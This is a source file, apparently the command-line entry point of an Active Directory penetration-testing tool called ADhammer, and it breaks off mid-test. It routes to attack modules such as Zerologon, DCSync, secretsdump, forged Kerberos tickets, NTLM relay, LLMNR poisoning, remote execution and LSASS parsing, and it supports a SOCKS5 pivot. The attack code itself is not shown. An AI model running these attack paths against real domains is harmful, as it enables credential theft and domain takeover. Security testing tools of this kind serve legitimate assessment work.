///   `dcerpc`/`smb2-client`/`ntlmssp` at `debug` (wire-layer detail for bug reports).
/// - `-vvv` = trace: everything, incl. per-attribute LDAP decode + NDR field tracing.
/// - No flag = default `warn` (or honor `RUST_LOG` when set).
///
/// `ldap3` is **pinned at `warn`** at every level — it can log bind payloads containing
/// credentials in the clear. Secrets stay off the trace per the `Redacted<T>` discipline.
fn build_tracing_filter(verbosity: u8, debug_alias: bool) -> tracing_subscriber::EnvFilter {
    use tracing_subscriber::EnvFilter;
    // Fold the legacy `--debug` alias into the numeric verbosity: --debug means at least -vv.
    let level = if debug_alias {
        verbosity.max(2)
    } else {
        verbosity
    };
    match level {
        0 => EnvFilter::try_from_default_env().unwrap_or_else(|_| EnvFilter::new("warn")),
        1 => EnvFilter::try_new(
            "warn,adhammer=info,adhammer_collector=info,adhammer_checks=info,\
             adhammer_graph=info,adhammer_kerberos=info,adhammer_report=info,dcerpc=warn",
        )
        .expect("static filter is well-formed"),
        2 => EnvFilter::try_new(
            "warn,adhammer=debug,adhammer_collector=debug,adhammer_checks=debug,\
             adhammer_graph=debug,adhammer_kerberos=debug,adhammer_report=debug,\
             dcerpc=debug,smb2_client=debug,ntlmssp=debug,ldap3=warn",
        )
        .expect("static filter is well-formed"),
        _ => EnvFilter::try_new(
            "info,adhammer=trace,adhammer_collector=trace,adhammer_checks=trace,\
             adhammer_graph=trace,adhammer_kerberos=trace,adhammer_report=trace,\
             adhammer_sysvol=trace,dcerpc=trace,smb2_client=trace,ntlmssp=trace,ldap3=warn",
        )
        .expect("static filter is well-formed"),
    }
}

/// WS-INT-VVV (1.4.7): bare `adhammer` (no subcommand) → interactive guided session.
/// A human-in-front-of-terminal explicitly asked for guided mode; default that context to
/// trace verbosity so the log filter is ready for the wire mechanism (BIND, AUTH3,
/// sealed WRAP, NDR decode, TGS-REQ/REP, LDAP search/response) — most of that wire
/// trace ISN'T emitted yet (dcerpc/smb2-client/ntlmssp carry ~zero trace/debug calls
/// today; transport-level wire tracing is blocked on the upstream sibling-crate
/// publish cascade), but adhammer's own INFO
/// narrations DO fire under the
/// StageChecklist. `-v` counts the user typed still layer on but can't drop below
/// trace. `--quiet-interactive` opts out (demos / screenshots). Scripted subcommand
/// paths (`adhammer scan …` etc.) are unaffected — they keep their default-warn /
/// user-specified verbosity.
fn effective_interactive_verbosity(cmd_is_none: bool, quiet: bool, user_verbosity: u8) -> u8 {
    if cmd_is_none && !quiet && user_verbosity < 3 {
        3
    } else {
        user_verbosity
    }
}

/// Select the process-wide Rustls provider before any dependency builds a TLS client.
///
/// The optional `mssql` feature enables `ms-tds`, which activates Rustls's `ring` feature while
/// ADhammer's LDAP and AD CS paths activate `aws-lc-rs`. With both crate features present,
/// Rustls deliberately refuses to guess and its implicit `ClientConfig::builder()` panics unless
/// the application installs a provider first.
/// Restore the default SIGPIPE disposition on Unix.
///
/// Rust's runtime sets SIGPIPE to `SIG_IGN`, so the first `println!` to a pipe
/// whose reader has gone away (`adhammer … | head`) returns EPIPE and the macro
/// panics with "failed printing to stdout: Broken pipe". Resetting to `SIG_DFL`
/// makes the process terminate quietly via SIGPIPE (the conventional behaviour
/// for `| head`). No-op on non-Unix.
#[cfg(unix)]
fn reset_sigpipe() {
    // SAFETY: a single libc call setting a process-global signal disposition to
    // a constant, with no shared state.
    unsafe {
        libc::signal(libc::SIGPIPE, libc::SIG_DFL);
    }
}
#[cfg(not(unix))]
fn reset_sigpipe() {}

fn install_rustls_crypto_provider() -> Result<()> {
    rustls::crypto::aws_lc_rs::default_provider()
        .install_default()
        .map_err(|_| {
            anyhow::anyhow!("Rustls crypto provider was initialized before ADhammer startup")
        })
}

#[tokio::main]
async fn main() -> Result<()> {
    reset_sigpipe();
    install_rustls_crypto_provider()?;
    enable_windows_console();
    validate_secret_argv(&std::env::args().skip(1).collect::<Vec<_>>())?;
    // Q3: `--version` carries build provenance (commit + date); `-V` stays short.
    let cli = {
        use clap::{CommandFactory, FromArgMatches};
        // Leak once: a process-lifetime version string clap can hold as &'static.
        let lv: &'static str = Box::leak(adhammer_core::build::long_version().into_boxed_str());
        let matches = Cli::command().long_version(lv).get_matches();
        match Cli::from_arg_matches(&matches) {
            Ok(c) => c,
            Err(e) => e.exit(),
        }
    };
    // Q9: `--no-color` folds into the NO_COLOR convention the ui layer already honors.
    if cli.no_color {
        std::env::set_var("NO_COLOR", "1");
    }
    // Q4: `--quiet` suppresses decorative stderr chrome (data + errors unaffected).
    crate::ui::set_quiet(cli.quiet);
    // Native speed: `--fast` or ADHAMMER_FAST=1 strips deliberate pacing.
    adhammer_core::speed::set_native(
        cli.fast
            || std::env::var("ADHAMMER_FAST")
                .map(|v| v != "0" && !v.is_empty())
                .unwrap_or(false),
    );
    if cli.examples {
        print!("{QUICKSTART}");
        return Ok(());
    }
    if cli.examples_json {
        print!("{}", recipes::render_quickstart_json());
        println!();
        return Ok(());
    }
    let effective_verbosity =
        effective_interactive_verbosity(cli.cmd.is_none(), cli.quiet_interactive, cli.verbosity);
    tracing_subscriber::fmt()
        .with_target(false)
        .with_env_filter(build_tracing_filter(effective_verbosity, cli.debug))
        .init();

    // Register the SOCKS5 pivot (if any) before any connection is made. Every owned transport
    // (smb2-client, dcerpc) and the in-tree TCP dials consult this global.
    if let Some(spec) = &cli.socks {
        match smb2_client::socks::Socks5::parse(spec) {
            Some(cfg) => {
                ui::info(&format!("routing all TCP through SOCKS5 {}", cfg.proxy));
                smb2_client::socks::set_proxy(Some(cfg));
            }
            None => {
                anyhow::bail!("invalid --socks value '{spec}' (expected [user:pass@]host:port)");
            }
        }
    }

    match cli.cmd {
        None => {
            // WS-1.4.7-P2-E: forward whether we auto-forced verbose so the banner tip
            // only prints when the auto-force actually fired.
            let verbose_auto_forced =
                cli.cmd.is_none() && !cli.quiet_interactive && cli.verbosity < 3;
            interactive::run(cli.old, cli.no_save, verbose_auto_forced).await
        }
        Some(Command::Completions(a)) => {
            // WS-UX-COMPLETIONS (1.5.1): print the completion script and exit — no session.
            use clap::CommandFactory;
            let mut c = Cli::command();
            clap_complete::generate(a.shell, &mut c, "adhammer", &mut std::io::stdout());
            Ok(())
        }
        Some(Command::Man) => {
            // WS-UX-MANPAGE (1.5.1): render the roff man page and exit — no session.
            use clap::CommandFactory;
            use std::io::Write;
            let mut buf: Vec<u8> = Vec::new();
            clap_mangen::Man::new(Cli::command())
                .render(&mut buf)
                .and_then(|()| std::io::stdout().write_all(&buf))?;
            Ok(())
        }
        Some(cmd) => {
            // JSON AttackResult envelope is the DEFAULT for attack/enum/dump (machine-first);
            // --text forces human. Scan/auto/check/setup always render the human report (handled
            // inside dispatch_json, which routes them straight to `dispatch`).
            // Say so instead of silently ignoring --json/--text on those verbs.
            warn_inert_output_flags(&cmd, cli.json, cli.text);
            let res = if cli.text {
                dispatch(cmd).await
            } else {
                dispatch_json(cmd).await
            };
            // WS-UX-ERRORS (1.5.1): when we recognize the failure class, make a named fix the
            // headline (anyhow context) with the raw error as the cause — so no verb dead-ends
            // on an opaque dump. Unrecognized errors pass through untouched.
            //
            // 1.5.3: single source of truth. When an inner stage (guided/auto
            // `connect_with_stages`) already attached a named `→ cause:` hint, do NOT re-classify
            // the whole chain here — re-reading the embedded hint text can trip `classify_bind`
            // on a stray keyword (e.g. "signing" inside a scheme/port-swap cause) and print a
            // top-line `fix:` that contradicts the inner cause. The inner line is authoritative.
            res.map_err(|e| {
                let chain = format!("{e:#}");
                if chain.contains("→ cause:") {
                    return e;
                }
                match diag::fix_hint(&chain) {
                    Some(fix) => e.context(format!("fix: {fix}")),
                    None => e,
                }
            })
        }
    }
}

const SECRET_VALUE_FLAGS: &[&str] = &[
    "--password",
    "--nt-hash",
    "--account-password",
    "--template-password",
    "--krbtgt-aes256",
    "--service-aes256",
    "--pwdkey",
    "--restore",
    "--restore-password",
];

fn validate_secret_argv(args: &[String]) -> Result<()> {
    fn safe_reference(value: &str) -> bool {
        value.is_empty() || value.starts_with("env:") || value.starts_with("@file:")
    }

    let mut index = 0;
    while index < args.len() {
        let argument = &args[index];
        if let Some((flag, value)) = argument.split_once('=') {
            if SECRET_VALUE_FLAGS.contains(&flag) && !safe_reference(value) {
                anyhow::bail!(
                    "literal credential arguments are refused for {flag}; use env:VAR, @file:PATH, or the secure prompt"
                );
            }
        } else if SECRET_VALUE_FLAGS.contains(&argument.as_str()) {
            if let Some(value) = args.get(index + 1) {
                if !safe_reference(value) {
                    anyhow::bail!(
                        "literal credential arguments are refused for {argument}; use env:VAR, @file:PATH, or the secure prompt"
                    );
                }
                index += 1;
            }
        }
        index += 1;
    }
    Ok(())
}

async fn dispatch_json(cmd: Command) -> Result<()> {
    // Report/audit/config commands own their human output — never JSON-wrap them.
    if matches!(
        cmd,
        Command::Scan(_)
            | Command::Auto(_)
            | Command::Check(_)
            | Command::Setup(_)
            | Command::Run(_)
            | Command::Doctor(_)
            | Command::Gaps
    ) {
        return dispatch(cmd).await;
    }

    let cmd_str = format!("adhammer {}", cmd_label(&cmd));
    let exe = std::env::current_exe().context("locate adhammer binary for JSON wrapper")?;
    // Run the child in TEXT mode so it does NOT re-enter this wrapper (JSON now defaults on) —
    // otherwise every wrapped command would recurse into another wrapper indefinitely.
    let mut child_args = args_without_json(std::env::args().skip(1).collect());
    child_args.push("--text".to_string());
    let output = std::process::Command::new(exe)
        .args(&child_args)
        .stdin(std::process::Stdio::inherit())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .output()
        .context("run child command for JSON wrapper")?;

    // F-B4 (1.5.1) — first-wave typed JSON: for verbs whose text output is
    // deterministic (roast/laps/gmsa) emit a structured doc instead of the
    // text-in-evidence blob. Falls back to the original envelope for every
    // other verb — nothing regresses.
    let stdout_s = String::from_utf8_lossy(&output.stdout).to_string();
    let stderr_s = String::from_utf8_lossy(&output.stderr).to_string();
    if let Some(typed) = typed_json::try_structured(&cmd_str[9..], &stdout_s, &stderr_s) {
        #[derive(serde::Serialize)]
        struct TypedResult<'a> {
            command: &'a str,
            success: bool,
            typed: typed_json::Structured,
            /// Retained for cross-consumer compatibility: the raw text is kept
            /// in `evidence` alongside the structured `typed` payload. Scripts
            /// that already grep the text keep working.
            evidence: String,
        }
        let tr = TypedResult {
            command: &cmd_str,
            success: output.status.success(),
            typed,
            evidence: merge_output(&output.stdout, &output.stderr),
        };
        println!("{}", serde_json::to_string_pretty(&tr)?);
    } else {
        let ar = adhammer_core::AttackResult {
            command: cmd_str,
            success: output.status.success(),
            evidence: merge_output(&output.stdout, &output.stderr),
            finding_id: None,
        };
        println!("{}", serde_json::to_string_pretty(&ar)?);
    }

    if output.status.success() {
        Ok(())
    } else {
        anyhow::bail!("wrapped command exited with {}", output.status);
    }
}

/// `--json` / `--text` are inert on the always-human verbs (`scan`/`auto`/`check`/`setup`),
/// which own their rendering. Tell the operator instead of silently ignoring the flag — a
/// scripted `scan --json` should not appear to work while emitting a human report.
fn warn_inert_output_flags(cmd: &Command, json: bool, text: bool) {
    let human_only = matches!(
        cmd,
        Command::Scan(_) | Command::Auto(_) | Command::Check(_) | Command::Setup(_)
    );
    if !human_only {
        return;
    }
    let label = cmd_label(cmd);
    if json {
        ui::warn(&format!(
            "--json has no effect on `{label}` — it renders a report. \
             Use `--format json` (or `--out <file>.json`) for machine output."
        ));
    }
    if text {
        ui::warn(&format!(
            "--text has no effect on `{label}` — it always renders a human report."
        ));
    }
}

fn args_without_json(args: Vec<String>) -> Vec<String> {
    args.into_iter().filter(|arg| arg != "--json").collect()
}

fn merge_output(stdout: &[u8], stderr: &[u8]) -> String {
    let stdout = String::from_utf8_lossy(stdout).trim().to_string();
    let stderr = String::from_utf8_lossy(stderr).trim().to_string();
    match (stdout.is_empty(), stderr.is_empty()) {
        (true, true) => String::new(),
        (false, true) => stdout,
        (true, false) => stderr,
        (false, false) => format!("{stdout}\n{stderr}"),
    }
}

fn cmd_label(cmd: &Command) -> &'static str {
    match cmd {
        Command::Scan(_) => "scan",
        Command::Enum(e) => match e {
            EnumCmd::Samr(_) => "enum samr",
            EnumCmd::Lsa(_) => "enum lsa",
            EnumCmd::Net(_) => "enum net",
            EnumCmd::Dns(_) => "enum dns",
            EnumCmd::Esc8(_) => "enum esc8-epa",
            EnumCmd::Adcs(_) => "enum adcs",
            EnumCmd::Esc(_) => "enum esc",
            EnumCmd::Posture(_) => "enum posture",
            EnumCmd::Sessions(_) => "enum sessions",
            EnumCmd::Wkssvc(_) => "enum wkssvc",
            EnumCmd::Hku(_) => "enum hku",
            EnumCmd::Sccm(_) => "enum sccm",
            EnumCmd::Scom(_) => "enum scom",
            EnumCmd::KrbUsers(_) => "enum krb-users",
            EnumCmd::Web(_) => "enum web",
            EnumCmd::Nullbind(_) => "enum nullbind",
            EnumCmd::RpcNull(_) => "enum rpc-null",
            EnumCmd::Shares(_) => "enum shares",
            EnumCmd::Host(_) => "enum host",
            EnumCmd::Sysvol(_) => "enum sysvol",
            EnumCmd::LdapInfo(_) => "enum ldap-info",
            EnumCmd::LdapUsers(_) => "enum ldap-users",
            EnumCmd::AnonServices(_) => "enum anon-services",
        },
        Command::Attack(a) => match a {
            AttackCmd::Roast(_) => "attack roast",
            AttackCmd::Spray(_) => "attack spray",
            AttackCmd::Abuse(_) => "attack abuse",
            AttackCmd::Coerce(_) => "attack coerce",
            AttackCmd::Zerologon(_) => "attack zerologon",
            AttackCmd::Rbcd(_) => "attack rbcd",
            AttackCmd::Constrained(_) => "attack constrained",
            AttackCmd::Asktgt(_) => "attack asktgt",
            AttackCmd::Pre2k(_) => "attack pre2k",
            AttackCmd::Dcsync(_) => "attack dcsync",
            AttackCmd::Capture(_) => "attack capture",
            AttackCmd::Poison(_) => "attack poison",
            AttackCmd::Relay(_) => "attack relay",
            AttackCmd::Exec(_) => "attack exec",
            AttackCmd::Atexec(_) => "attack atexec",
            AttackCmd::Wmiexec(_) => "attack wmiexec",
            AttackCmd::Secretsdump(_) => "attack secretsdump",
            AttackCmd::NtdsOffline(_) => "attack ntds-offline",
            AttackCmd::RelayListen(_) => "attack relay-listen",
            AttackCmd::Gmsa(_) => "attack gmsa",
            AttackCmd::Laps(_) => "attack laps",
            AttackCmd::Winrm(_) => "attack winrm",
            AttackCmd::Esc1(_) => "attack esc1",
            AttackCmd::Esc17(_) => "attack esc17",
            AttackCmd::Forge(_) => "attack forge",
            AttackCmd::IcprEsc1(_) => "attack icpr-esc1",
            AttackCmd::Golden(_) => "attack golden",
            AttackCmd::Diamond(_) => "attack diamond",
            AttackCmd::Unpac(_) => "attack unpac",
            AttackCmd::DpapiMasterKey(_) => "attack dpapi-master-key",
            AttackCmd::Silver(_) => "attack silver",
            AttackCmd::Ptt(_) => "attack ptt",
            AttackCmd::Unconstrained(_) => "attack unconstrained",
            AttackCmd::Badsuccessor(_) => "attack badsuccessor",
            AttackCmd::Esc4(_) => "attack esc4",
            AttackCmd::Shadowcred(_) => "attack shadowcred",
            AttackCmd::Dcshadow(_) => "attack dcshadow",
            AttackCmd::Mssql(_) => "attack mssql",
            AttackCmd::Dns(_) => "attack dns",
        },
        Command::Check(_) => "check adcs",
        Command::Auto(_) => "auto",
        Command::Setup(s) => match s {
            setup::SetupCmd::Krb5(_) => "setup krb5",
        },
        Command::Run(_) => "run",
        Command::Doctor(_) => "doctor",
        Command::Completions(_) => "completions",
        Command::Man => "man",
        Command::Gaps => "gaps",
        Command::Kerb(k) => match k {
            attacks::kerb::KerbCmd::Pkinit(_) => "kerb pkinit",
            attacks::kerb::KerbCmd::U2uNt(_) => "kerb u2u-nt",
            attacks::kerb::KerbCmd::TrustMint(_) => "kerb trust-mint",
            attacks::kerb::KerbCmd::TrustDump(_) => "kerb trust-dump",
        },
        Command::Creds(c) => match c {
            attacks::creds::CredsCmd::GppDecrypt(_) => "creds gpp-decrypt",
            attacks::creds::CredsCmd::KdbxExtract(_) => "creds kdbx-extract",
            attacks::creds::CredsCmd::Pwquality(_) => "creds pwquality",
        },
        Command::Ldap(l) => match l {
            attacks::ldap::LdapCmd::Auth(_) => "ldap auth",
        },
        Command::Lsa(l) => match l {
            attacks::lsa_offline::LsaCmd::LsassParse(_) => "lsa lsass-parse",
        },
    }
}

/// If a listener bind failed for lack of privilege, append the operational
/// remedy. Privileged ports (SMB 445, NBT-NS 137) need root or a capability; a
/// bare "permission denied" otherwise strands the operator with no next step.
fn privileged_bind_hint(e: anyhow::Error, what: &str) -> anyhow::Error {
    let msg = e.to_string().to_ascii_lowercase();
    let privileged = msg.contains("permission denied")
        || msg.contains("os error 13") // EACCES (Unix)
        || msg.contains("os error 10013") // WSAEACCES (Windows)
        || msg.contains("access is denied");
    if privileged {
        return e.context(format!(
            "[hint] {what} needs a privileged bind — re-run as root (`sudo -E adhammer …`) \
             or grant the capability once: \
             `sudo setcap cap_net_bind_service,cap_net_raw+ep $(command -v adhammer)`"
        ));
    }
    e
}

async fn dispatch(cmd: Command) -> Result<()> {
    match cmd {
        Command::Scan(a) => attacks::scan::scan(a).await,
        Command::Enum(EnumCmd::Samr(a)) => attacks::samr::samr(a).await,
        Command::Enum(EnumCmd::Lsa(a)) => attacks::lsa::lsa(a).await,
        Command::Enum(EnumCmd::Net(a)) => enums::net::netenum(a).await,
        Command::Enum(EnumCmd::Dns(a)) => enums::dns::dnsenum(a).await,
        Command::Enum(EnumCmd::Adcs(a)) => enums::adcs::adcsenum(a).await,
        Command::Enum(EnumCmd::Esc8(a)) => enums::esc8::probe(a).await,
        Command::Enum(EnumCmd::Esc(a)) => enums::esc_registry::esc_registry_scan(a).await,
        Command::Enum(EnumCmd::Posture(a)) => enums::posture::posture_scan(a).await,
        Command::Enum(EnumCmd::Sessions(a)) => enums::sessions::sessions(a).await,
        Command::Enum(EnumCmd::Wkssvc(a)) => enums::sessions::wkssvc_enum(a).await,
        Command::Enum(EnumCmd::Hku(a)) => enums::sessions::hku_enum(a).await,
        Command::Enum(EnumCmd::Sccm(a)) => enums::sccm::sccmenum(a).await,
        Command::Enum(EnumCmd::Scom(a)) => enums::sccm::scomenum(a).await,
        Command::Enum(EnumCmd::KrbUsers(a)) => enums::krb::krbenum(a).await,
        Command::Enum(EnumCmd::Web(a)) => enums::web::webenum(a).await,
        Command::Enum(EnumCmd::Nullbind(a)) => enums::nullbind::nullbind(a).await,
        Command::Enum(EnumCmd::RpcNull(a)) => enums::rpcnull::rpcnull(a).await,
        Command::Enum(EnumCmd::Shares(a)) => enums::shares::shares(a).await,
        Command::Enum(EnumCmd::Host(a)) => enums::host::host(a).await,
        Command::Enum(EnumCmd::Sysvol(a)) => enums::sysvol::sysvol(a).await,
        Command::Enum(EnumCmd::LdapInfo(a)) => enums::ldap_info::ldap_info(a).await,
        Command::Enum(EnumCmd::LdapUsers(a)) => enums::ldap_users::ldap_users(a).await,
        Command::Enum(EnumCmd::AnonServices(a)) => enums::anon_services::anon_services(a).await,
        Command::Attack(AttackCmd::Roast(a)) => attacks::roast::roast(a).await,
        Command::Attack(AttackCmd::Spray(a)) => attacks::spray::spray(a).await,
        Command::Attack(AttackCmd::Abuse(a)) => attacks::abuse::abuse(a).await,
        Command::Attack(AttackCmd::Coerce(a)) => attacks::coerce::coerce(a).await,
        Command::Attack(AttackCmd::Zerologon(a)) => attacks::zerologon::zerologon(a).await,
        Command::Attack(AttackCmd::Rbcd(a)) => attacks::rbcd::rbcd(a).await,
        Command::Attack(AttackCmd::Constrained(a)) => attacks::rbcd::rbcd(a).await,
        Command::Attack(AttackCmd::Asktgt(a)) => attacks::asktgt::asktgt(a).await,
        Command::Attack(AttackCmd::Pre2k(a)) => attacks::pre2k::pre2k(a).await,
        Command::Attack(AttackCmd::Dcsync(a)) => attacks::dcsync::dcsync(a).await,
        Command::Attack(AttackCmd::Capture(a)) => smb2_client::server::capture(&a.listen)
            .await
            .map_err(Into::into)
            .map_err(|e| privileged_bind_hint(e, "SMB capture listener on :445")),
        Command::Attack(AttackCmd::Poison(a)) => poison::poison(a.spoof_ip)
            .await
            .map_err(|e| privileged_bind_hint(e, "LLMNR/NBT-NS poisoner on :5355/:137")),
        Command::Attack(AttackCmd::Relay(a)) => attacks::relay::relay(a).await,
        Command::Attack(AttackCmd::Exec(a)) => attacks::exec_pack::exec_cmd(a).await,
        Command::Attack(AttackCmd::Atexec(a)) => attacks::exec_pack::atexec_cmd(a).await,
        Command::Attack(AttackCmd::Wmiexec(a)) => attacks::exec_pack::wmiexec_cmd(a).await,
        Command::Attack(AttackCmd::Secretsdump(a)) => attacks::secretsdump::secretsdump(a).await,
        Command::Attack(AttackCmd::NtdsOffline(a)) => attacks::ntds_offline::ntds_offline(a).await,
        Command::Attack(AttackCmd::RelayListen(a)) => attacks::relay_listen::relay_listen(a).await,
        Command::Attack(AttackCmd::Gmsa(a)) => attacks::gmsa::gmsa(a).await,
        Command::Attack(AttackCmd::Laps(a)) => attacks::laps::laps(a).await,
        Command::Attack(AttackCmd::Winrm(a)) => attacks::winrm_exec::winrm_exec(a).await,
        Command::Attack(AttackCmd::Esc1(a)) => attacks::esc1::esc1(a).await,
        Command::Attack(AttackCmd::Esc17(a)) => attacks::esc17::esc17(a).await,
        Command::Attack(AttackCmd::Forge(a)) => attacks::forge::forge(a).await,
        Command::Attack(AttackCmd::IcprEsc1(a)) => attacks::icpr_esc1::icpr_esc1(a).await,
        Command::Attack(AttackCmd::Golden(a)) => attacks::golden::golden(a).await,
        Command::Attack(AttackCmd::Diamond(a)) => attacks::diamond::diamond(a).await,
        Command::Attack(AttackCmd::Unpac(a)) => attacks::unpac::unpac(a).await,
        Command::Attack(AttackCmd::DpapiMasterKey(a)) => {
            attacks::dpapi_mk::dpapi_master_key(a).await
        }
        Command::Attack(AttackCmd::Silver(a)) => attacks::silver::silver(a).await,
        Command::Attack(AttackCmd::Ptt(a)) => {
            // Emit the deprecation notice when the operator reached us through the `pth` alias.
            if std::env::args().any(|a| a == "pth") {
                ui::warn(
                    "`attack pth` is deprecated (industry PTH = pass-the-hash); \
                     use `attack ptt` (pass-the-ticket). Alias will be removed in 1.5.0.",
                );
            }
            attacks::ptt::pth(a).await
        }
        Command::Attack(AttackCmd::Unconstrained(a)) => {
            attacks::unconstrained::unconstrained(a).await
        }
        Command::Attack(AttackCmd::Badsuccessor(a)) => attacks::badsuccessor::badsuccessor(a).await,
        Command::Attack(AttackCmd::Esc4(a)) => attacks::esc4::esc4(a).await,
        Command::Attack(AttackCmd::Shadowcred(a)) => attacks::shadowcred::shadowcred(a).await,
        Command::Attack(AttackCmd::Dcshadow(a)) => dcshadow(*a).await,
        Command::Attack(AttackCmd::Mssql(a)) => attacks::mssql::mssql(a).await,
        Command::Attack(AttackCmd::Dns(a)) => attacks::dns::dns(a).await,
        Command::Check(CheckCmd::Adcs(a)) => checks::adcs::check_adcs(a).await,
        Command::Check(CheckCmd::Wdigest(a)) => checks::wdigest::check_wdigest(a).await,
        Command::Setup(setup::SetupCmd::Krb5(a)) => setup::krb5::run(a).await,
        Command::Run(a) => blackbox::run(a).await,
        Command::Doctor(a) => doctor::doctor(a).await,
        Command::Kerb(attacks::kerb::KerbCmd::Pkinit(a)) => attacks::kerb::pkinit(a).await,
        Command::Kerb(attacks::kerb::KerbCmd::U2uNt(a)) => attacks::unpac::unpac(a).await,
        Command::Kerb(attacks::kerb::KerbCmd::TrustMint(a)) => attacks::kerb::trust_mint(a).await,
        Command::Kerb(attacks::kerb::KerbCmd::TrustDump(a)) => attacks::kerb::trust_dump(a).await,
        Command::Creds(attacks::creds::CredsCmd::GppDecrypt(a)) => {
            attacks::creds::gpp_decrypt(a).await
        }
        Command::Creds(attacks::creds::CredsCmd::KdbxExtract(a)) => {
            attacks::creds::kdbx_extract(a).await
        }
        Command::Creds(attacks::creds::CredsCmd::Pwquality(a)) => {
            attacks::creds::pwquality(a).await
        }
        Command::Ldap(attacks::ldap::LdapCmd::Auth(a)) => attacks::ldap::auth(a).await,
        Command::Lsa(attacks::lsa_offline::LsaCmd::LsassParse(a)) => {
            attacks::lsa_offline::lsass_parse(a).await
        }
        // Handled in main() before dispatch (prints the script + exits); never reached here.
        Command::Completions(_) => unreachable!("completions is handled before dispatch"),
        Command::Man => unreachable!("man is handled before dispatch"),
        Command::Gaps => {
            gap_hint::print_gaps_table();
            Ok(())
        }
        Command::Auto(a) => {
            guided::guided(guided::GuidedArgs {
                url: a.url,
                user: a.user,
                password: a.password,
                insecure: a.insecure,
                host: a.host,
                domain: a.domain,
                realm: a.realm,
                kdc: a.kdc,
                out: a.out,
                yes: a.yes,
                no_impact: a.no_impact,
                allow_plaintext_ldap: a.allow_plaintext_ldap,
            })
            .await
        }
    }
}

#[cfg(test)]
mod rustls_provider_tests {
    use super::install_rustls_crypto_provider;

    #[test]
    fn implicit_client_builder_has_a_process_provider() {
        install_rustls_crypto_provider().unwrap();
        let _ = rustls::ClientConfig::builder();
    }
}

// fn rbcd moved to attacks::rbcd in arch-0.

// fn asktgt moved to `attacks::asktgt` in arch-0.
// fn dcsync moved to attacks::dcsync in arch-0.

// fn sessions / fn wkssvc_enum / fn hku_enum moved to `enums::sessions` in arch-0.

// fn dcsync_all moved to attacks::dcsync in arch-0.

/// Resolve a credential-flag value that came in through argv. If the operator
/// passed an empty `--password` / `--nt-hash` (the recommended way to avoid the
/// `ps` / shell-history leak), we fall back to the matching env var — currently
/// `ADHAMMER_PASSWORD` and `ADHAMMER_NT_HASH`. Non-empty argv values pass
/// through unchanged (backwards-compatible; scripts that already inline
/// creds keep working). When the flag was not set AND the env var is empty,
/// we return the empty string and let the downstream call fail with its own
/// domain-specific error, so we don't confuse "meant to set it, forgot" with
/// "this attack doesn't actually need auth".
///
/// Rationale: the boss review flagged that every subcommand takes secrets
/// straight on argv (`sec-2`), leaking to `ps`, `~/.bash_history`, sudo logs.
///
/// Resolution order (first non-empty wins):
///
/// 1. `--password env:VAR` — read from the named environment variable.
/// 2. `--password @file:/path/to/pw` — read from file (trailing \r\n trimmed).
/// 3. `$ADHAMMER_PASSWORD` env var.
/// 4. Interactive prompt (only when stdin is a TTY) via `dialoguer::Password`.
/// 5. Empty string — downstream code returns its own "needs password" error.
///
/// Literal values are rejected: they remain visible to process listings and
/// shell history, and the JSON wrapper would otherwise reproduce them in a
/// child process.
pub(crate) fn resolve_secret(
    argv_value: impl AsRef<str>,
    env_key: &str,
) -> Result<adhammer_core::SecretString> {
    let argv_value = argv_value.as_ref();
    if let Some(referenced_key) = argv_value.strip_prefix("env:") {
        anyhow::ensure!(
            !referenced_key.is_empty()
                && referenced_key
                    .bytes()
                    .all(|b| b == b'_' || b.is_ascii_alphanumeric())
                && !referenced_key.as_bytes()[0].is_ascii_digit(),
            "invalid environment-variable reference in credential argument"
        );
        return std::env::var(referenced_key)
            .map(adhammer_core::SecretString::new)
            .with_context(|| {
                format!("credential environment variable {referenced_key} is not set")
            });
    }
    if let Some(path) = argv_value.strip_prefix("@file:") {
        let raw =
            std::fs::read_to_string(path).with_context(|| format!("read password file {path}"))?;
        // Strip a single trailing newline (Unix or Windows) — a file created with
        // `echo pw > pw.txt` invariably has one; passing it through would break the bind.
        return Ok(raw.trim_end_matches(['\n', '\r']).to_string().into());
    }
    if !argv_value.is_empty() {
        return Ok(argv_value.to_owned().into());
    }
    if let Ok(v) = std::env::var(env_key) {
        if !v.is_empty() {
            return Ok(v.into());
        }
    }
    use std::io::IsTerminal;
    if std::io::stdin().is_terminal() {
        let pw = dialoguer::Password::new()
            .with_prompt(format!("password (or set {env_key})"))
            .interact()
            .context("read password from tty")?;
        return Ok(pw.into());
    }
    Ok(String::new().into())
}

#[cfg(test)]
mod resolve_secret_tests {
    use super::{args_without_json, merge_output, resolve_secret, validate_secret_argv};
    use std::io::Write as _;

    #[test]
    fn already_parsed_secret_is_preserved() {
        std::env::remove_var("ADHAMMER_TEST_UNSET");
        let got = resolve_secret("literal-pw", "ADHAMMER_TEST_UNSET").unwrap();
        assert_eq!(got.expose_secret(), "literal-pw");
    }

    #[test]
    fn argv_guard_rejects_both_literal_forms() {
        for args in [
            vec![
                "attack".into(),
                "spray".into(),
                "--password".into(),
                "pw".into(),
            ],
            vec!["attack".into(), "asktgt".into(), "--nt-hash=0011".into()],
        ] {
            assert!(validate_secret_argv(&args).is_err());
        }
    }

    #[test]
    fn argv_guard_allows_secret_references() {
        let args = vec![
            "attack".into(),
            "asktgt".into(),
            "--password=env:ADH_PW".into(),
            "--nt-hash".into(),
            "@file:C:\\secrets\\hash.txt".into(),
        ];
        validate_secret_argv(&args).unwrap();
    }

    #[test]
    fn env_var_used_when_argv_empty() {
        std::env::set_var("ADHAMMER_TEST_ENV_HIT", "from-env");
        let got = resolve_secret("", "ADHAMMER_TEST_ENV_HIT").unwrap();
        std::env::remove_var("ADHAMMER_TEST_ENV_HIT");
        assert_eq!(got.expose_secret(), "from-env");
    }

    #[test]
    fn explicit_env_reference_is_resolved() {
        std::env::set_var("ADHAMMER_TEST_EXPLICIT_ENV", "from-explicit-env");
        let got = resolve_secret("env:ADHAMMER_TEST_EXPLICIT_ENV", "ADHAMMER_UNUSED").unwrap();
        std::env::remove_var("ADHAMMER_TEST_EXPLICIT_ENV");
        assert_eq!(got.expose_secret(), "from-explicit-env");
    }

    #[test]
    fn explicit_env_reference_fails_closed() {
        std::env::remove_var("ADHAMMER_TEST_EXPLICIT_MISSING");
        let err =
            resolve_secret("env:ADHAMMER_TEST_EXPLICIT_MISSING", "ADHAMMER_UNUSED").unwrap_err();
        assert!(format!("{err:#}")
            .contains("credential environment variable ADHAMMER_TEST_EXPLICIT_MISSING is not set"));
    }

    #[test]
    fn malformed_env_reference_is_rejected() {
        for value in ["env:", "env:1STARTS_WITH_DIGIT", "env:HAS-DASH"] {
